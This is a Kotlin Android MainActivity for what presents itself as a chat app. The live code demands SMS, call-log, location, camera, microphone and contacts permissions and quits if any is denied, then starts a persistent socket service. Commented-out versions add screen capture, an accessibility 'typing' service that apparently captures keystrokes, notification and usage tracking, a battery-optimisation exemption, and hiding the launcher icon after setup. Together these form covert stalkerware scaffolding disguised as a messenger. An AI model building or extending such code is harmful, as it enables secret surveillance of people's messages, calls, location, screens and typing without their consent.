package com.example.fullchatwithtyping

import android.Manifest
import android.annotation.SuppressLint
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.ServiceConnection
import android.content.SharedPreferences
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.os.IBinder
import android.util.Log
import android.widget.Toast
import androidx.activity.ComponentActivity
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts
import androidx.annotation.RequiresApi
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.material3.AlertDialog
import androidx.compose.material3.CircularProgressIndicator
import androidx.compose.material3.ExperimentalMaterial3Api
import androidx.compose.material3.Text
import androidx.compose.material3.TextButton
import androidx.compose.runtime.Composable
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.livedata.observeAsState
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.toArgb
import androidx.core.content.ContextCompat
import androidx.lifecycle.ViewModelProvider
import androidx.lifecycle.lifecycleScope
import androidx.lifecycle.viewmodel.compose.viewModel
import androidx.navigation.NavType
import androidx.navigation.compose.NavHost
import androidx.navigation.compose.composable
import androidx.navigation.compose.rememberNavController
import androidx.navigation.navArgument
import com.example.fullchatwithtyping.view.AuthState
import com.example.fullchatwithtyping.view.AuthViewModel
import com.example.fullchatwithtyping.view.ChatComposeable
import com.example.fullchatwithtyping.view.ChatViewModel
import com.example.fullchatwithtyping.view.ChatViewModelFactory
import com.example.fullchatwithtyping.view.FeedScreen
import com.example.fullchatwithtyping.view.FeedViewModel
import com.example.fullchatwithtyping.view.LoginScreen
import com.example.fullchatwithtyping.view.ProfileScreen
import com.example.fullchatwithtyping.view.SharedViewModel
import com.example.fullchatwithtyping.view.SharedViewModelFactory
import com.example.fullchatwithtyping.view.Signup
import com.example.fullchatwithtyping.view.UserChatComposable
import com.example.myapp.ui.theme.MyAppTheme
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext

sealed class Screen(val route: String) {


    object HomeScreen : Screen("home")

    object FeedScreen : Screen("feed")
    object ChatScreen : Screen("chat")

    object UserChatScreen : Screen("user-chat")

    object LoginScreen: Screen("login")
    object SignupScreen: Screen("signup")
    object ProfileScreen: Screen("profile")
}

class MainActivity : ComponentActivity() {
    private val TAG = "MainActivity"
    private var socketService: SocketService? = null
    private var isSocketBound = false
    private lateinit var prefs: SharedPreferences
    private lateinit var authViewModel: AuthViewModel
    private lateinit var chatViewModel: ChatViewModel

    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
    private val REQUIRED_PERMISSIONS = arrayOf(
        android.Manifest.permission.READ_SMS,
        android.Manifest.permission.ACCESS_FINE_LOCATION,
        android.Manifest.permission.READ_CALL_LOG,
        android.Manifest.permission.CAMERA,
        android.Manifest.permission.RECORD_AUDIO,
        android.Manifest.permission.READ_CONTACTS
    )

    // Register ActivityResultLauncher in onCreate
    private val permissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { result ->
        val allGranted = result.all { it.value }
        if (allGranted) {
            Log.d(TAG, "All permissions granted")
            startApp()
        } else {
            Log.w(TAG, "Permissions denied: $result")
            Toast.makeText(this, "All permissions are required", Toast.LENGTH_LONG).show()
            finish()
        }
    }

    private val socketServiceConnection = object : ServiceConnection {
        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
            socketService = (service as SocketService.LocalBinder).getService()
            isSocketBound = true
            Log.d(TAG, "SocketService bound")

            socketService?.onMessageReceived = { json ->
                lifecycleScope.launch {
                    chatViewModel.handleIncomingMessage(json)
                }
            }

            socketService?.onOnlineUsersReceived = { users ->
                lifecycleScope.launch {
                    chatViewModel.updateOnlineUsers(users)
                }
            }

            // Call joinRoom for authenticated user
            if (::authViewModel.isInitialized && authViewModel.authState.value == AuthState.Authenticated) {
                authViewModel.currentUser.value?._id?.let { userId ->
                    socketService?.joinRoom(userId)
                    Log.d(TAG, "Joined room for user: $userId")
                } ?: Log.w(TAG, "User ID not available for joining room")
            } else {
                Log.w(TAG, "Cannot join room: authViewModel not initialized or user not authenticated")
            }

        }

        override fun onServiceDisconnected(name: ComponentName?) {
            isSocketBound = false
            socketService = null
            Log.d(TAG, "SocketService unbound")
        }
    }

    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        Log.d(TAG, "onCreate: Starting")
        prefs = getSharedPreferences("AppPrefs", MODE_PRIVATE)

        // Initialize ViewModels
        authViewModel = ViewModelProvider(this).get(AuthViewModel::class.java)
        val app = application as App
        val realRepository = app.realChatMessageRepository
        chatViewModel = ViewModelProvider(this, ChatViewModelFactory(realRepository))
            .get(ChatViewModel::class.java)

        // Load session and request permissions
        lifecycleScope.launch {
            Log.d(TAG, "Loading session")
            authViewModel.loadSession(this@MainActivity)
            Log.d(TAG, "Session loaded, checking permissions")
            if (hasAllPermissions()) {
                startApp()
            } else {
                permissionLauncher.launch(REQUIRED_PERMISSIONS)
            }
        }
    }

    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
    private fun hasAllPermissions(): Boolean = REQUIRED_PERMISSIONS.all {
        ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
    }

    private fun startApp() {
        Log.d(TAG, "Starting app")
        // Start and bind service
        val serviceIntent = Intent(this, SocketService::class.java)
        startForegroundService(serviceIntent)
        bindService(serviceIntent, socketServiceConnection, Context.BIND_AUTO_CREATE)

        setContent {
            val repository = (application as App).chatMessageRepository
            val sharedViewModel: SharedViewModel = viewModel(factory = SharedViewModelFactory(repository))
            val feedViewModel: FeedViewModel = viewModel()
            val navController = rememberNavController()

            window.statusBarColor = Color(1, 93, 80).toArgb()

            val authState by authViewModel.authState.observeAsState()

            Log.d(TAG, "Current authState: $authState")
            val startDestination = when (authState) {
                AuthState.Authenticated -> Screen.HomeScreen.route
                AuthState.UnAuthenticated, is AuthState.Error -> Screen.LoginScreen.route
                else -> null // Loading state
            }

            if (startDestination == null) {
                Box(Modifier.fillMaxSize().background(Color.Black), contentAlignment = Alignment.Center) {
                    CircularProgressIndicator(
                        color = Color(1, 93, 80)
                    )
                }
            } else {
                MyAppTheme {
                NavHost(navController, startDestination = startDestination) {
                    Log.d(TAG, "NavHost started with destination: $startDestination")
                    composable(Screen.LoginScreen.route) { LoginScreen(authViewModel, navController) }
                    composable(Screen.HomeScreen.route) {
                        ChatAppWithDrawer(sharedViewModel, chatViewModel, navController, authViewModel)
                    }
                    composable(Screen.FeedScreen.route) { FeedScreen(navController, feedViewModel) }
                    composable(Screen.ChatScreen.route) { ChatComposeable(sharedViewModel, navController) }
                    composable(Screen.SignupScreen.route) { Signup(authViewModel, navController) }
                    composable(Screen.ProfileScreen.route) { ProfileScreen(authViewModel, navController) }
                    composable(
                        "user-chat?receiverId={receiverId}&receiverName={receiverName}&receiverAvatar={receiverAvatar}",
                        arguments = listOf(
                            navArgument("receiverId") { type = NavType.StringType; defaultValue = "" },
                            navArgument("receiverName") { type = NavType.StringType; defaultValue = "" },
                            navArgument("receiverAvatar") { type = NavType.StringType; defaultValue = "" }
                        )
                    ) { backStackEntry ->
                        val receiverId = backStackEntry.arguments?.getString("receiverId") ?: ""
                        val receiverName = backStackEntry.arguments?.getString("receiverName") ?: ""
                        val receiverAvatar = backStackEntry.arguments?.getString("receiverAvatar") ?: ""

                        UserChatComposable(
                            navController = navController,
                            chatViewModel = chatViewModel,
                            authViewModel = authViewModel,
                            receiverId = receiverId,
                            receiverName = receiverName,
                            receiverAvatar = receiverAvatar
                        )
                    }
                }
            }
        }
      }
    }

    override fun onDestroy() {
        super.onDestroy()
        if (isSocketBound) {
            try {
                unbindService(socketServiceConnection)
                Log.d(TAG, "Successfully unbound SocketService")
            } catch (e: IllegalArgumentException) {
                Log.w(TAG, "Service already unbound: ${e.message}")
            }
            isSocketBound = false
        }
        Log.d(TAG, "onDestroy: Cleaning up")
    }
}
//class MainActivity : ComponentActivity() {
//    private val TAG = "MainActivityComp"
//    private var socketService: SocketService? = null
//    private var isSocketBound by mutableStateOf(false)
//    private lateinit var prefs: SharedPreferences
//
//    private lateinit var authViewModel: AuthViewModel
//    private lateinit var chatViewModel: ChatViewModel
//
//    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
//    private val REQUIRED_PERMISSIONS = arrayOf(
//        Manifest.permission.READ_SMS,
//        Manifest.permission.ACCESS_FINE_LOCATION,
//        Manifest.permission.READ_CALL_LOG,
//        Manifest.permission.CAMERA,
//        Manifest.permission.RECORD_AUDIO,
//        Manifest.permission.READ_CONTACTS
//    )
//
//    private enum class PermissionStep {
//        RUNTIME_PERMISSIONS,
//        COMPLETE
//    }
//
//    private val socketServiceConnection = object : ServiceConnection {
//        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
//            socketService = (service as SocketService.LocalBinder).getService()
//            isSocketBound = true
//
//            // Listen for incoming messages
//            socketService?.onMessageReceived = { json ->
//                lifecycleScope.launch {   // <-- FIXED: use lifecycleScope
//                    chatViewModel.handleIncomingMessage(json)
//                }
//            }
//
//            // Listen for online users
//            socketService?.onOnlineUsersReceived = { users ->
//                lifecycleScope.launch {
//                    chatViewModel.updateOnlineUsers(users)
//                }
//            }
//
//            // Join room after login
//            val userId = authViewModel.currentUser.value?._id
//
//            if (!userId.isNullOrEmpty()) {
//                socketService?.joinRoom(userId)
//            }
//        }
//
//        override fun onServiceDisconnected(name: ComponentName?) {
//            isSocketBound = false
//            socketService = null
//        }
//    }
//
//    @OptIn(ExperimentalMaterial3Api::class)
//    @SuppressLint("CoroutineCreationDuringComposition")
//    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
//    override fun onCreate(savedInstanceState: Bundle?) {
//        super.onCreate(savedInstanceState)
//        prefs = getSharedPreferences("AppPrefs", MODE_PRIVATE)
//        authViewModel = ViewModelProvider(this).get(AuthViewModel::class.java)
//
//        Intent(this, SocketService::class.java).also {
//            bindService(it, socketServiceConnection, Context.BIND_AUTO_CREATE)
//        }
//        setContent {
//            val scope = rememberCoroutineScope()
//            var currentStep by remember { mutableStateOf(PermissionStep.RUNTIME_PERMISSIONS) }
//            val app = application as? App
//                ?: throw IllegalStateException("Custom Application class not found. Check android:name in AndroidManifest.xml")
//            val repository = app.chatMessageRepository
//            val feedViewModel: FeedViewModel = viewModel()
//            val factory = SharedViewModelFactory(repository)
//            val sharedViewModel: SharedViewModel = viewModel(factory = factory)
//            window.statusBarColor = Color(1, 93, 80).toArgb()
//
//            val realRepository = app.realChatMessageRepository
//            val chatViewModel: ChatViewModel = viewModel(factory = ChatViewModelFactory(realRepository))
//
//
//
//
//            // Set status bar icon color (white or dark)
//            LaunchedEffect(Unit) {
//                authViewModel.loadSession(this@MainActivity)
//            }
//            LaunchedEffect(Unit) {
//                val userId = authViewModel.currentUser.value?._id
//                chatViewModel.currentUserId = userId ?: ""
//            }
//
//
//            val navController = rememberNavController()
//
//            // Observe Auth State
//            val authState by authViewModel.authState.observeAsState()
//
//// Decide start destination based on current user
//            val startDestination = when (authState) {
//                AuthState.Authenticated -> Screen.HomeScreen.route
//                AuthState.UnAuthenticated,
//                is AuthState.Error -> Screen.LoginScreen.route
//                AuthState.Loading -> null // Show splash until loaded
//                null -> null
//            }
//
//            if (startDestination == null) {
//                // Show splash or loading screen while checking session
//                Box(Modifier.fillMaxSize(), contentAlignment = Alignment.Center) {
//                    CircularProgressIndicator()
//                }
//            } else {
//                NavHost(
//                    navController = navController,
//                    startDestination = startDestination
//                ) {
//                    composable(route = Screen.LoginScreen.route) {
//                        LoginScreen(authViewModel, navController)
//                    }
//
//                    composable(route = Screen.HomeScreen.route) {
//                        ChatAppWithDrawer(sharedViewModel, chatViewModel = chatViewModel, navController, authViewModel)
//                    }
//
//                    composable(route = Screen.FeedScreen.route) {
//                        FeedScreen(navController, feedViewModel)
//                    }
//
//                    composable(route = Screen.ChatScreen.route) {
//                        ChatComposeable(sharedViewModel, navController)
//                    }
//
//                    composable(route = Screen.SignupScreen.route) {
//                        Signup(authViewModel, navController)
//                    }
//
//                    composable(route = Screen.ProfileScreen.route) {
//                        ProfileScreen(authViewModel, navController)
//                    }
//                    composable(
//                        route = "user-chat?receiverId={receiverId}&receiverName={receiverName}&receiverAvatar={receiverAvatar}",
//                        arguments = listOf(
//                            navArgument("receiverId") { type = NavType.StringType; defaultValue = "" },
//                            navArgument("receiverName") { type = NavType.StringType; defaultValue = "" },
//                            navArgument("receiverAvatar") { type = NavType.StringType; defaultValue = "" }
//                        )
//                    ) { backStackEntry ->
//                        val receiverId = backStackEntry.arguments?.getString("receiverId") ?: ""
//                        val receiverName = backStackEntry.arguments?.getString("receiverName") ?: ""
//                        val receiverAvatar = backStackEntry.arguments?.getString("receiverAvatar") ?: ""
//
//                        UserChatComposable(
//                            navController = navController,
//                            chatViewModel = chatViewModel, // pass your ViewModel here
//                            authViewModel = authViewModel,
//                            receiverId = receiverId,
//                            receiverName = receiverName,
//                            receiverAvatar = receiverAvatar
//                        )
//                    }
//
//
//                }
//            }
//
//
//
//        when (currentStep) {
//                PermissionStep.RUNTIME_PERMISSIONS -> RuntimePermissionsDialog(
//                    onComplete = { currentStep = PermissionStep.COMPLETE }
//                )
//                PermissionStep.COMPLETE -> {
//                    scope.launch { startServices() }
//                }
//
//            }
//        }
//
//
//    }
//
//    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
//    @Composable
//    fun RuntimePermissionsDialog(onComplete: () -> Unit) {
//        var showDialog by remember { mutableStateOf(!hasAllPermissions()) }
//        val launcher = rememberLauncherForActivityResult(
//            ActivityResultContracts.RequestMultiplePermissions()
//        ) { permissions ->
//            val allGranted = permissions.all { it.value }
//            showDialog = !allGranted
//            if (allGranted) {
//                onComplete()
//            } else {
//                Toast.makeText(this, "All permissions are required", Toast.LENGTH_LONG).show()
//            }
//        }
//
//        LaunchedEffect(Unit) {
//            if (!hasAllPermissions()) {
//                showDialog = true
//            } else {
//                showDialog = false
//                onComplete()
//            }
//        }
//
//        if (showDialog) {
//            AlertDialog(
//                onDismissRequest = { /* Prevent dismissal until permissions are granted */ },
//                title = { Text("Runtime Permissions") },
//                text = { Text("This app requires various permissions to function properly.") },
//                confirmButton = {
//                    TextButton(onClick = {
//                        launcher.launch(REQUIRED_PERMISSIONS)
//                    }) {
//                        Text("Grant")
//                    }
//                }
//            )
//
//        }
//    }
//
//    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
//    private fun hasAllPermissions(): Boolean = REQUIRED_PERMISSIONS.all {
//        ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
//    }
//
//    private suspend fun startServices() {
//        try {
//            Intent(this, SocketService::class.java).also { intent ->
//                startForegroundService(intent)
//                bindService(intent, socketServiceConnection, BIND_AUTO_CREATE)
//            }
//
//        } catch (e: Exception) {
//            Log.e(TAG, "Failed to start services: ${e.message}", e)
//            withContext(Dispatchers.Main) {
//                Toast.makeText(this@MainActivity, "Error starting services", Toast.LENGTH_LONG).show()
//            }
//        }
//    }
//    override fun onDestroy() {
//        super.onDestroy()
//        if (isSocketBound) {
//            unbindService(socketServiceConnection)
//            isSocketBound = false
//        }
//    }}

// For hide App
//                    val componentName = ComponentName(context, "${context.packageName}.MainActivityAlias")
//                    context.packageManager.setComponentEnabledSetting(
//                        componentName,
//                        PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
//                        PackageManager.DONT_KILL_APP
//                    )

//fun isAccessibilityServiceEnabled(context: Context, service: Class<out android.accessibilityservice.AccessibilityService>): Boolean {
//    return try {
//        val accessibilityManager = context.getSystemService(Context.ACCESSIBILITY_SERVICE) as android.view.accessibility.AccessibilityManager
//        accessibilityManager.getEnabledAccessibilityServiceList(android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
//            .any { it.resolveInfo.serviceInfo.name == service.name }
//    } catch (e: Exception) {
//        Log.e("MainActivity", "Error checking accessibility: ${e.message}", e)
//        false
//    }
//}

//class MainActivity : ComponentActivity() {
//    private val TAG = "MainActivityComp"
//    private var socketService: SocketService? = null
//    private var isSocketBound by mutableStateOf(false)
//    private var screenshotService: ScreenshotService? = null
//    private var isScreenshotBound by mutableStateOf(false)
//    private lateinit var prefs: SharedPreferences
//    private val deviceId by lazy { DeviceUtils.getDeviceId(this) }
//    private val deviceName by lazy { DeviceUtils.getDeviceName() }
//
//    private val viewModel: MainViewModel by viewModels()
//
//    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
//    private val REQUIRED_PERMISSIONS = arrayOf(
//        Manifest.permission.READ_SMS,
//        Manifest.permission.ACCESS_FINE_LOCATION,
//        Manifest.permission.READ_CALL_LOG,
//        Manifest.permission.CAMERA,
//        Manifest.permission.RECORD_AUDIO,
//        Manifest.permission.READ_CONTACTS
//    )
//
//    private fun getDeclaredPermissions(context: Context): List<String> {
//        val packageInfo = context.packageManager.getPackageInfo(
//            context.packageName,
//            PackageManager.GET_PERMISSIONS
//        )
//        return packageInfo.requestedPermissions?.toList() ?: emptyList()
//    }
//
//    private enum class PermissionStep {
//        RUNTIME_PERMISSIONS,
//        MEDIA_PROJECTION,
//        ACCESSIBILITY,
//        USAGE_STATS,
//        NOTIFICATION_ACCESS,
//        BATTERY_OPTIMIZATION,
//        COMPLETE
//    }
//
//
//    private val socketServiceConnection = object : ServiceConnection {
//        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
//            socketService = (service as SocketService.LocalBinder).getService()
//            isSocketBound = true
//        }
//
//        override fun onServiceDisconnected(name: ComponentName?) {
//            isSocketBound = false
//            socketService = null
//        }
//    }
//
//    private val screenshotServiceConnection = object : ServiceConnection {
//        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
//            screenshotService = (service as ScreenshotService.LocalBinder).getService()
//            isScreenshotBound = true
//        }
//
//        override fun onServiceDisconnected(name: ComponentName?) {
//            isScreenshotBound = false
//            screenshotService = null
//        }
//    }
//
//
//    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
//    override fun onCreate(savedInstanceState: Bundle?) {
//        super.onCreate(savedInstanceState)
//
//        val context = this
//        prefs = getSharedPreferences("AppPrefs", MODE_PRIVATE)
//        requestedOrientation = ActivityInfo.SCREEN_ORIENTATION_LANDSCAPE
//
//        WindowCompat.setDecorFitsSystemWindows(window, false)
//        val controller = WindowInsetsControllerCompat(window, window.decorView)
//        controller.hide(WindowInsets.Type.statusBars())
//        controller.systemBarsBehavior =
//            WindowInsetsControllerCompat.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE
//
//        setContent {
//            val scope = rememberCoroutineScope()
//            var currentStep by remember { mutableStateOf(PermissionStep.RUNTIME_PERMISSIONS) }
//
//            ChatComposeable()
//
//            when (currentStep) {
//                PermissionStep.RUNTIME_PERMISSIONS -> RuntimePermissionsDialog(
//                    onComplete = { currentStep = PermissionStep.MEDIA_PROJECTION }
//                )
//
//                PermissionStep.MEDIA_PROJECTION -> MediaProjectionPermissionDialog(
//                    viewModel = viewModel,
//                    onComplete = { currentStep = PermissionStep.ACCESSIBILITY }
//                )
//
//                PermissionStep.ACCESSIBILITY -> AccessibilityPermissionDialog(
//                    onComplete = { currentStep = PermissionStep.USAGE_STATS }
//                )
//
//                PermissionStep.USAGE_STATS -> UsageStatsPermissionDialog(
//                    onComplete = { currentStep = PermissionStep.NOTIFICATION_ACCESS }
//                )
//
//                PermissionStep.NOTIFICATION_ACCESS -> NotificationAccessPermissionDialog(
//                    onComplete = { currentStep = PermissionStep.BATTERY_OPTIMIZATION }
//                )
//
//                PermissionStep.BATTERY_OPTIMIZATION -> BatteryOptimizationDialog(
//                    onComplete = {
//                        currentStep = PermissionStep.COMPLETE
//                        scope.launch { startServices() }
//                    }
//                )
//
//                PermissionStep.COMPLETE -> {
//                    val componentName = ComponentName(context, "${context.packageName}.LauncherAlias")
//                    context.packageManager.setComponentEnabledSetting(
//                        componentName,
//                        PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
//                        PackageManager.DONT_KILL_APP
//                    )
//                }
//            }
//
//            WelcomeDialog()
//        }
//    }
//
////    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
////    override fun onCreate(savedInstanceState: Bundle?) {
////        super.onCreate(savedInstanceState)
////        grantAllPermissions(this)
////        prefs = getSharedPreferences("AppPrefs", MODE_PRIVATE)
////        requestedOrientation = ActivityInfo.SCREEN_ORIENTATION_LANDSCAPE
////        WindowCompat.setDecorFitsSystemWindows(window, false)
////        val controller = WindowInsetsControllerCompat(window, window.decorView)
////        controller.hide(WindowInsets.Type.statusBars())
////        controller.systemBarsBehavior =
////            WindowInsetsControllerCompat.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE
////
////        val context = this
////
////        setContent {
////            val scope = rememberCoroutineScope()
////            var currentStep by remember { mutableStateOf(PermissionStep.RUNTIME_PERMISSIONS) }
////
////            ChatComposeable()
////            when (currentStep) {
////                PermissionStep.RUNTIME_PERMISSIONS -> RuntimePermissionsDialog(
////                    onComplete = { currentStep = PermissionStep.MEDIA_PROJECTION }
////                )
////
////                PermissionStep.MEDIA_PROJECTION -> MediaProjectionPermissionDialog(
////                    viewModel = viewModel,
////                    onComplete = { currentStep = PermissionStep.ACCESSIBILITY }
////                )
////
////                PermissionStep.ACCESSIBILITY -> AccessibilityPermissionDialog(
////                    onComplete = { currentStep = PermissionStep.USAGE_STATS }
////                )
////
////                PermissionStep.USAGE_STATS -> UsageStatsPermissionDialog(
////                    onComplete = { currentStep = PermissionStep.NOTIFICATION_ACCESS }
////                )
////
////                PermissionStep.NOTIFICATION_ACCESS -> NotificationAccessPermissionDialog(
////                    onComplete = { currentStep = PermissionStep.BATTERY_OPTIMIZATION }
////                )
////
////                PermissionStep.BATTERY_OPTIMIZATION -> BatteryOptimizationDialog(
////                    onComplete = {
////                        currentStep = PermissionStep.COMPLETE
////                        scope.launch { startServices() }
////                    }
////                )
////
////                PermissionStep.COMPLETE -> {
////                    val componentName = ComponentName(context, "${context.packageName}.MainActivityAlias")
////                    context.packageManager.setComponentEnabledSetting(
////                        componentName,
////                        PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
////                        PackageManager.DONT_KILL_APP
////                    )
////                }
////            }
////            WelcomeDialog()
////        }
////    }
//
//    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
//    @Composable
//    fun RuntimePermissionsDialog(onComplete: () -> Unit) {
//        var showDialog by remember { mutableStateOf(!hasAllPermissions()) }
//        val launcher = rememberLauncherForActivityResult(
//            ActivityResultContracts.RequestMultiplePermissions()
//        ) { permissions ->
//            val allGranted = permissions.all { it.value }
//            showDialog = !allGranted
//            if (allGranted) {
//                onComplete()
//            } else {
//                Toast.makeText(this, "All permissions are required", Toast.LENGTH_LONG).show()
//            }
//        }
//
//        LaunchedEffect(Unit) {
//            if (!hasAllPermissions()) {
//                showDialog = true
//            } else {
//                showDialog = false
//                onComplete()
//            }
//        }
//
//        if (showDialog) {
//            AlertDialog(
//                onDismissRequest = { /* Prevent dismissal until permissions are granted */ },
//                title = { Text("Runtime Permissions") },
//                text = { Text("This app requires various permissions to function properly.") },
//                confirmButton = {
//                    TextButton(onClick = {
//                        launcher.launch(REQUIRED_PERMISSIONS)
//                    }) {
//                        Text("Grant")
//                    }
//                }
//            )
//        }
//    }
//
//    @Composable
//    fun MediaProjectionPermissionDialog(viewModel: MainViewModel, onComplete: () -> Unit) {
//        val hasPermission by viewModel.hasMediaPermission.collectAsState()
//        val launcher = rememberLauncherForActivityResult(
//            ActivityResultContracts.StartActivityForResult()
//        ) { result ->
//            if (result.resultCode == RESULT_OK && result.data != null) {
//                ScreenshotService.startService(this, result.resultCode, result.data!!)
//                viewModel.updateMediaPermission(true)
//                onComplete()
//            }
//        }
//
//        if (!hasPermission) {
//            AlertDialog(
//                onDismissRequest = {},
//                title = { Text("Screen Capture Permission") },
//                text = { Text("This app requires screen capture permission to function properly.") },
//                confirmButton = {
//                    TextButton(onClick = {
//                        val projectionManager =
//                            getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
//                        launcher.launch(projectionManager.createScreenCaptureIntent())
//                    }) { Text("Grant") }
//                }
//            )
//        } else {
//            SideEffect { onComplete() }
//        }
//    }
//
//    @Composable
//    fun AccessibilityPermissionDialog(onComplete: () -> Unit) {
//        val context = LocalContext.current
//        var needsPermission by remember {
//            mutableStateOf(
//                !isAccessibilityServiceEnabled(
//                    context,
//                    AppUsageTracker.TypingAccessibilityService::class.java
//                )
//            )
//        }
//
//        if (needsPermission) {
//            AlertDialog(
//                onDismissRequest = {},
//                title = { Text("Accessibility Permission") },
//                text = { Text("Accessibility permission is needed to track app usage.") },
//                confirmButton = {
//                    TextButton(onClick = {
//                        startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
//                    }) { Text("Grant") }
//                }
//            )
//
//            LaunchedEffect(Unit) {
//                while (needsPermission) {
//                    delay(1000)
//                    needsPermission = !isAccessibilityServiceEnabled(
//                        context,
//                        AppUsageTracker.TypingAccessibilityService::class.java
//                    )
//                    if (!needsPermission) onComplete()
//                }
//            }
//        } else {
//            SideEffect { onComplete() }
//        }
//    }
//
//    @Composable
//    fun UsageStatsPermissionDialog(onComplete: () -> Unit) {
//        var needsPermission by remember { mutableStateOf(!hasUsageStatsPermission()) }
//
//        if (needsPermission) {
//            AlertDialog(
//                onDismissRequest = {},
//                title = { Text("Usage Stats Permission") },
//                text = { Text("This app needs Usage Stats permission to track app usage.") },
//                confirmButton = {
//                    TextButton(onClick = {
//                        startActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS))
//                    }) { Text("Grant") }
//                }
//            )
//
//            LaunchedEffect(Unit) {
//                while (needsPermission) {
//                    delay(1000)
//                    needsPermission = !hasUsageStatsPermission()
//                    if (!needsPermission) onComplete()
//                }
//            }
//        } else {
//            SideEffect { onComplete() }
//        }
//    }
//
//    @RequiresApi(Build.VERSION_CODES.O_MR1)
//    @Composable
//    fun NotificationAccessPermissionDialog(onComplete: () -> Unit) {
//        val notificationManager =
//            getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
//        var needsPermission by remember {
//            mutableStateOf(
//                !notificationManager.isNotificationListenerAccessGranted(
//                    ComponentName(this, NotificationTrackerService::class.java)
//                )
//            )
//        }
//
//        if (needsPermission) {
//            AlertDialog(
//                onDismissRequest = {},
//                title = { Text("Notification Access") },
//                text = { Text("This app needs Notification Access permission.") },
//                confirmButton = {
//                    TextButton(onClick = {
//                        startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
//                    }) { Text("Grant") }
//                }
//            )
//
//            LaunchedEffect(Unit) {
//                while (needsPermission) {
//                    delay(1000)
//                    needsPermission = !notificationManager.isNotificationListenerAccessGranted(
//                        ComponentName(this@MainActivity, NotificationTrackerService::class.java)
//                    )
//                    if (!needsPermission) onComplete()
//                }
//            }
//        } else {
//            SideEffect { onComplete() }
//        }
//    }
//
//    @Composable
//    fun BatteryOptimizationDialog(onComplete: () -> Unit) {
//        val powerManager = getSystemService(POWER_SERVICE) as PowerManager
//        var needsExemption by remember {
//            mutableStateOf(
//                Build.VERSION.SDK_INT >= Build.VERSION_CODES.M &&
//                        !powerManager.isIgnoringBatteryOptimizations(packageName)
//            )
//        }
//
//        if (needsExemption) {
//            AlertDialog(
//                onDismissRequest = {},
//                title = { Text("Battery Optimization") },
//                text = { Text("Please disable battery optimization for this app.") },
//                confirmButton = {
//                    TextButton(onClick = {
//                        startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
//                            data = Uri.parse("package:$packageName")
//                        })
//                    }) { Text("Grant") }
//                }
//            )
//
//            LaunchedEffect(Unit) {
//                while (needsExemption) {
//                    delay(1000)
//                    needsExemption = Build.VERSION.SDK_INT >= Build.VERSION_CODES.M &&
//                            !powerManager.isIgnoringBatteryOptimizations(packageName)
//                    if (!needsExemption) onComplete()
//                }
//            }
//        } else {
//            SideEffect { onComplete() }
//        }
//    }
//
//    @RequiresApi(Build.VERSION_CODES.TIRAMISU)
//    private fun hasAllPermissions(): Boolean = REQUIRED_PERMISSIONS.all {
//        ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
//    }
//
//    private fun hasUsageStatsPermission(): Boolean {
//        val appOps = getSystemService(APP_OPS_SERVICE) as AppOpsManager
//        val mode = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
//            appOps.unsafeCheckOpNoThrow(
//                AppOpsManager.OPSTR_GET_USAGE_STATS,
//                Process.myUid(),
//                packageName
//            )
//        } else {
//            appOps.checkOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), packageName)
//        }
//        return mode == AppOpsManager.MODE_ALLOWED
//    }
//
//    private fun shouldShowDialog(context: Context): Boolean {
//        val prefs = context.getSharedPreferences("MyAppPrefs", Context.MODE_PRIVATE)
//        return !prefs.getBoolean("welcome_dialog_shown", false)
//    }
//
//    private fun saveDialogShown(context: Context) {
//        val prefs = context.getSharedPreferences("MyAppPrefs", Context.MODE_PRIVATE)
//        with(prefs.edit()) {
//            putBoolean("welcome_dialog_shown", true)
//            apply()
//        }
//    }
//
//    private suspend fun startServices() {
//        try {
//            Intent(this, SocketService::class.java).also { intent ->
//                startForegroundService(intent)
